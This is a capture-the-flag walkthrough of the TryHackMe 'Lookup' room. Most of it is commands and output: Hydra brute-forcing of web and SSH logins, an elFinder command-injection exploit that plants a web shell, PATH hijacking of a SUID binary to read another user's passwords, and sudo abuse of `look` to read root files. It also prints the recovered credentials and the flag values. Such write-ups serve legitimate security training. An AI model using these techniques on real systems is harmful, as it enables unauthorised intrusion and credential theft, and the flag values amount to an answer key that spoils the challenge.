# Lookup

[TryHackMe room](https://tryhackme.com/room/lookup)

The machine exposes a login page and an elFinder file manager. We use the different login error messages to identify a valid account, then access the file manager and exploit its vulnerable PHP connector to obtain a shell as `www-data`. From there, a SUID program named `pwm` lets us retrieve the password candidates for the local user `think`. We use the recovered password to access SSH, read the user flag, and finally use the permitted `look` command to read the root flag.

## 1. Web enumeration

The initial Nmap scan found two open TCP ports:

| Port | Service | Version |
|---|---|---|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 80 | HTTP | Apache 2.4.41 Ubuntu |

The first scan used `10.114.142.242`. The machine was restarted later and the successful SSH session used `10.113.141.177`; TryHackMe can assign a different IP to a new instance.

A request to the IP redirected to `lookup.thm`:

```bash
curl -I http://<TARGET_IP>
```

We added the current target address to `/etc/hosts`, mapping both hostnames to the same machine:

```text
<TARGET_IP> lookup.thm files.lookup.thm
```

Gobuster was used to enumerate web paths:

```bash
gobuster dir -u http://lookup.thm -w /usr/share/wordlists/dirb/common.txt -x php,txt,html
```

The useful results were `index.php` and `login.php`. The login form sends a POST request to `login.php`, using the fields `username` and `password`.

## 2. Username enumeration and login

Two manual requests using the username `admin` returned different error messages:

```bash
curl -i -X POST http://lookup.thm/login.php -d "username=admin&password=password123"
curl -i -X POST http://lookup.thm/login.php -d "username=admin&password=admin"
```

One response said **Wrong username or password**, while the other said **Wrong password**. This difference suggested that the application reveals whether a username exists. This behaviour is known as username enumeration.

Hydra tested a list of usernames with a fixed password:

```bash
hydra -L /usr/share/seclists/Usernames/Names/names.txt -p password123 lookup.thm http-post-form "/login.php:username=^USER^&password=^PASS^:F=try again"
```

The result identified a valid web account:

```text
[80][http-post-form] host: lookup.thm
login: jose
password: password123
```

We used these credentials to access the site. The file manager was hosted at `files.lookup.thm`.

## 3. elFinder and the initial shell

The file manager used elFinder 2.1.47. Exploit-DB contained a PHP connector command-injection proof of concept for this version, identified as CVE-2019-9194.

We searched for the exploit and copied it to the working directory:

```bash
searchsploit elfinder
searchsploit -m 46481
```

The script was written for Python 2.7. It also expects a local JPEG named `SecSignal.jpg`, so we created one:

```bash
python3 -c 'from PIL import Image; Image.new("RGB",(100,100),"white").save("SecSignal.jpg","JPEG")'
file SecSignal.jpg
```

We ran the proof of concept against the elFinder application:

```bash
python2 46481.py http://files.lookup.thm/elFinder/
```

The script uploaded the image, triggered the vulnerable rotation operation, and created a PHP web shell:

```text
[*] Uploading the malicious image...
[*] Running the payload...
[+] Pwned! :)
[+] Getting the shell...
$
```

We confirmed the account:

```bash
whoami
```

```text
www-data
```

This gave us our initial foothold on the Linux host.

## 4. Local enumeration and the pwm binary

The local account list showed that `think` exists and has UID/GID 1000:

```bash
cat /etc/passwd
```

Relevant entry:

```text
think:x:1000:1000:,,,:/home/think:/bin/bash
```

We then searched for SUID executables:

```bash
find / -perm -4000 -type f 2>/dev/null
```

Among the standard system binaries, the search returned the custom program `/usr/sbin/pwm`.

Its permissions on this instance were:

```text
-rwsr-sr-x 1 root root 17176 Jan 11 2024 /usr/sbin/pwm
```

The owner is `root` and the SUID bit is set. When executed, the program runs with the effective privileges of its owner.

Running it as `www-data` showed how it identifies the current account and where it looks for a password file:

```bash
/usr/sbin/pwm
```

```text
[!] Running 'id' command to extract the username and user ID (UID)
[!] ID: www-data
[-] File /home/www-data/.passwords not found
```

The strings inside the binary provided more information:

```bash
strings /usr/sbin/pwm
```

Relevant strings:

```text
[!] Running 'id' command to extract the username and user ID (UID)
/home/%s/.passwords
[-] File /home/%s/.passwords not found
```

The program runs `id` to obtain the username, then uses that name to build the path to `.passwords`. It invokes `id` without an absolute path, so the command search order in `PATH` is relevant.

## 5. PATH hijacking and password discovery

We created a replacement `id` command in `/tmp`. It prints the identity string for `think`, whose UID and GID are both 1000.

```bash
echo 'echo "uid=1000(think) gid=1000(think) groups=1000(think)"' > /tmp/id
chmod 755 /tmp/id
```

We tested the replacement by putting `/tmp` first in `PATH`:

```bash
PATH=/tmp:$PATH /tmp/id
```

The output was:

```text
uid=1000(think) gid=1000(think) groups=1000(think)
```

The web shell created by the Python exploit sends each command through a separate HTTP request. Because of this, changing `PATH` in one request did not persist into the next request. We therefore set the modified `PATH` in the same command that runs `pwm`:

```bash
PATH=/tmp:$PATH /usr/sbin/pwm
```

This time the program identified the user as `think` and printed the password candidates from `/home/think/.passwords`:

```text
[!] ID: think
jose1006
jose1004
jose1002
jose1001teles
jose100190
jose10001
jose10.asd
jose10+
jose0_07
jose0990
jose0986$
jose098130443
jose0981
jose0924
jose0923
jose0921
thepassword
jose(1993)
jose'sbabygurl
jose&vane
jose&takie
jose&samantha
jose&pam
jose&jlo
jose&jessica
jose&jessi
josemario.AKA(think)
jose.medina.
jose.mar
jose.luis.24.oct
jose.line
jose.leonardo100
jose.ivan
jose.i22
jose.hm
jose.hater
jose.fa
jose.f
jose.dont
jose.d
jose.com}
jose.com
jose.chepe_06
jose.a91
jose.a
jose.96.
jose.9298
jose.2856171
```

This exposed the password candidates stored in `think`'s home directory. The important part was not the password list itself, but the way the SUID binary used an externally resolved command to select the file path.

## 6. SSH access as think

We copied the password candidates into a local file named `password.txt`. The first Hydra command referenced `passwords.txt` and failed because the filename did not match. Using the correct filename worked:

```bash
hydra -l think -P password.txt -t 4 ssh://lookup.thm
```

Hydra found:

```text
[22][ssh] host: lookup.thm
login: think
password: josemario.AKA(think)
1 of 1 target successfully completed, 1 valid password found
```

We connected over SSH:

```bash
ssh think@lookup.thm
```

The login succeeded and gave us an interactive session as `think`.

## 7. User flag

The home directory contained `user.txt`, readable by the `think` group:

```bash
cat user.txt
```

The flag returned by this instance was:

```text
38375fb4dd8baa2b2039ac03d92b820e
```

## 8. Root flag

As `think`, we checked the permitted sudo commands:

```bash
sudo -l
```

The first password entry was rejected; the next authentication succeeded. The relevant permission was:

```text
User think may run the following commands on ip-10-113-141-177:
    (ALL) /usr/bin/look
```

The `look` command searches for lines beginning with a prefix. Passing an empty prefix makes it output all lines in the file. Since it can be run with root privileges, we used it to read the root flag:

```bash
sudo /usr/bin/look '' /root/root.txt
```

The flag returned by this instance was:

```text
5a285a9f257e45c68bb6c9f9f57d18e8
```

## 9. Flags

```text
user.txt: 38375fb4dd8baa2b2039ac03d92b820e
root.txt: 5a285a9f257e45c68bb6c9f9f57d18e8
```

These values belong to the instance used during this session. TryHackMe can assign a different IP address and different flag values to another instance.

## 10. What this machine covered

- HTTP username enumeration through different login error messages.
- Hydra against an HTTP POST login and an SSH service.
- Web directory enumeration with Gobuster.
- elFinder 2.1.47 command injection (CVE-2019-9194).
- Using an Exploit-DB Python 2 proof of concept to obtain a web shell.
- Linux account and SUID enumeration.
- PATH hijacking against a SUID binary.
- SSH access as a local user.
- Sudo privilege escalation through `look`.
